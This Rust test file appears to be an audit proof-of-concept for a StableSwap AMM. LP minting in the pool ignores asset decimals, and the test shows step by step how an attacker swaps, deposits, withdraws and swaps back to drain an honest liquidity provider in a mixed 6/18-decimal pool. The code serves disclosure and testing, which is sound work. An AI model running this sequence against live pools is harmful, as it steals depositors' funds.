//! MTH-H1: StableSwap LP minting computes D on raw amounts (ignores asset_decimals) while swaps
//! normalise with asset_decimals. In a mixed-decimal stable pool (6 / 18) an attacker can make the
//! 18-decimal side scarce with a near-peg swap, deposit that side, get an outsized LP share,
//! withdraw pro-rata and swap back, draining the honest LP.
use std::cell::RefCell;

use cosmwasm_std::{coin, Addr, Decimal};

use amm::fee::{Fee, PoolFee};
use amm::pool_manager::PoolType;
use common_testing::multi_test::stargate_mock::StargateMock;

use crate::tests::suite::TestingSuite;

const USDC: &str = "uusdc"; // 6 decimals
const POOL_ID: &str = "stable";

fn bal(suite: &mut TestingSuite, addr: &Addr, denom: &str) -> u128 {
    let out = RefCell::new(0u128);
    suite.query_balance(&addr.to_string(), denom.to_string(), |r| {
        *out.borrow_mut() = r.unwrap().amount.u128();
    });
    out.into_inner()
}

struct Outcome {
    /// attacker net change, normalised to 6-decimal "USD" units (signed)
    attacker_net_usd6: i128,
    /// honest LP net change after full withdrawal, normalised to 6-decimal units (signed)
    honest_net_usd6: i128,
    attacker_lp_share_bps: u128,
}

/// Runs the full scenario. `other_denom` has `other_dec` decimals; `scale` = 10^(other_dec-6).
fn run(other_denom: &str, other_dec: u8, scale: u128) -> Outcome {
    let one_m_usdc: u128 = 1_000_000 * 1_000_000; // 1M USDC, 6 decimals
    let one_m_other: u128 = one_m_usdc * scale; // 1M of the other stable
    let mut suite = TestingSuite::default_with_balances(
        vec![
            coin(10 * one_m_usdc, USDC),
            coin(10 * one_m_other, other_denom),
            coin(100_000u128, "uusd"),
            coin(100_000u128, "uom"),
        ],
        StargateMock::new("uom".to_string(), "8888".to_string()),
    );
    let creator = suite.creator();
    let alice = suite.senders[1].clone(); // honest LP
    let bob = suite.senders[2].clone(); // attacker

    let zero = Fee { share: Decimal::zero() };
    let pool_fees = PoolFee {
        protocol_fee: zero.clone(),
        swap_fee: Fee { share: Decimal::permille(3) },
        burn_fee: zero,
        extra_fees: vec![],
    };
    let mut denoms = vec![USDC.to_string(), other_denom.to_string()];
    let mut decs = vec![6u8, other_dec];
    if denoms[1] < denoms[0] {
        denoms.swap(0, 1);
        decs.swap(0, 1);
    }
    suite.instantiate_default().add_one_epoch().create_pool(
        &creator,
        denoms,
        decs,
        pool_fees,
        PoolType::StableSwap { amp: 100 },
        Some(POOL_ID.to_string()),
        vec![coin(1000, "uusd"), coin(8888, "uom")],
        |r| {
            r.unwrap();
        },
    );
    let pid = format!("o.{POOL_ID}");
    let lp_denom = suite.get_lp_denom(pid.clone());

    // honest LP: 1M / 1M
    suite.provide_liquidity(
        &alice,
        pid.clone(),
        None,
        None,
        None,
        None,
        vec![coin(one_m_usdc, USDC), coin(one_m_other, other_denom)],
        |r| {
            r.unwrap();
        },
    );
    let alice_lp = bal(&mut suite, &alice, &lp_denom);
    let alice_usdc0 = bal(&mut suite, &alice, USDC) + one_m_usdc;
    let alice_other0 = bal(&mut suite, &alice, other_denom) + one_m_other;

    let bob_usdc0 = bal(&mut suite, &bob, USDC);
    let bob_other0 = bal(&mut suite, &bob, other_denom);

    // 1. near-peg swap 800k USDC -> other
    suite.swap(
        &bob,
        other_denom.to_string(),
        None,
        Some(Decimal::percent(50)),
        None,
        pid.clone(),
        vec![coin(800_000 * 1_000_000, USDC)],
        |r| {
            r.unwrap();
        },
    );
    let got_other = bal(&mut suite, &bob, other_denom) - bob_other0;
    println!("[{other_denom}] swap 800k USDC -> {got_other} {other_denom}");

    // 2. two-asset deposit: 1 uusdc + all of the received other asset
    suite.provide_liquidity(
        &bob,
        pid.clone(),
        None,
        None,
        None,
        None,
        vec![coin(1, USDC), coin(got_other, other_denom)],
        |r| {
            r.unwrap();
        },
    );
    let bob_lp = bal(&mut suite, &bob, &lp_denom);
    let supply = RefCell::new(0u128);
    suite.query_lp_supply(pid.clone(), |r| {
        *supply.borrow_mut() = r.unwrap().amount.u128();
    });
    let supply = supply.into_inner();
    let share_bps = bob_lp * 10_000 / supply;
    println!("[{other_denom}] bob minted {bob_lp} LP of supply {supply} ({share_bps} bps); alice LP {alice_lp}");

    // 3. withdraw everything
    suite.withdraw_liquidity(&bob, pid.clone(), vec![coin(bob_lp, &lp_denom)], |r| {
        r.unwrap();
    });
    let other_after_withdraw = bal(&mut suite, &bob, other_denom) - bob_other0;
    println!(
        "[{other_denom}] after withdraw: usdc delta {} , {other_denom} delta {}",
        bal(&mut suite, &bob, USDC) as i128 - bob_usdc0 as i128,
        other_after_withdraw
    );

    // 4. swap the other asset back to USDC
    if other_after_withdraw > 0 {
        suite.swap(
            &bob,
            USDC.to_string(),
            None,
            Some(Decimal::percent(50)),
            None,
            pid.clone(),
            vec![coin(other_after_withdraw, other_denom)],
            |r| {
                r.unwrap();
            },
        );
    }
    let bob_usdc1 = bal(&mut suite, &bob, USDC);
    let bob_other1 = bal(&mut suite, &bob, other_denom);
    let attacker_net_usd6 = (bob_usdc1 as i128 - bob_usdc0 as i128)
        + (bob_other1 as i128 - bob_other0 as i128) / scale as i128;
    println!(
        "[{other_denom}] attacker final: usdc delta {}, {other_denom} delta {} => net {} uUSD",
        bob_usdc1 as i128 - bob_usdc0 as i128,
        bob_other1 as i128 - bob_other0 as i128,
        attacker_net_usd6
    );

    // honest LP exits
    suite.withdraw_liquidity(&alice, pid.clone(), vec![coin(alice_lp, &lp_denom)], |r| {
        r.unwrap();
    });
    let a_usdc = bal(&mut suite, &alice, USDC);
    let a_other = bal(&mut suite, &alice, other_denom);
    let honest_net_usd6 = (a_usdc as i128 - alice_usdc0 as i128)
        + (a_other as i128 - alice_other0 as i128) / scale as i128;
    println!(
        "[{other_denom}] alice withdraws {a_usdc}-{alice_usdc0} usdc, {a_other}-{alice_other0} {other_denom} => net {honest_net_usd6} uUSD"
    );

    Outcome {
        attacker_net_usd6,
        honest_net_usd6,
        attacker_lp_share_bps: share_bps,
    }
}

#[test]
fn scsi_mth_h1_mixed_decimals_stableswap_drain() {
    let one_m: i128 = 1_000_000 * 1_000_000;

    // Control: same-decimal (6/6) stable pool, identical attack sequence -> attacker loses.
    let control = run("uusdt", 6, 1);
    assert!(
        control.attacker_net_usd6 < 0,
        "control: attacker should not profit in same-decimal pool"
    );
    assert!(control.honest_net_usd6 >= 0, "control: honest LP should not lose");

    // Attack: 6/18 decimal stable pool.
    let attack = run("udai", 18, 1_000_000_000_000);
    // attacker profit > 10% of the pool (pool is 2M)
    assert!(
        attack.attacker_net_usd6 > one_m / 5,
        "attacker profit {} too small",
        attack.attacker_net_usd6
    );
    // honest LP loses a large part of 2M deposit
    assert!(
        attack.honest_net_usd6 < -(one_m / 5),
        "honest LP loss {} too small",
        attack.honest_net_usd6
    );
    println!(
        "control share {} bps / attack share {} bps",
        control.attacker_lp_share_bps, attack.attacker_lp_share_bps
    );
}
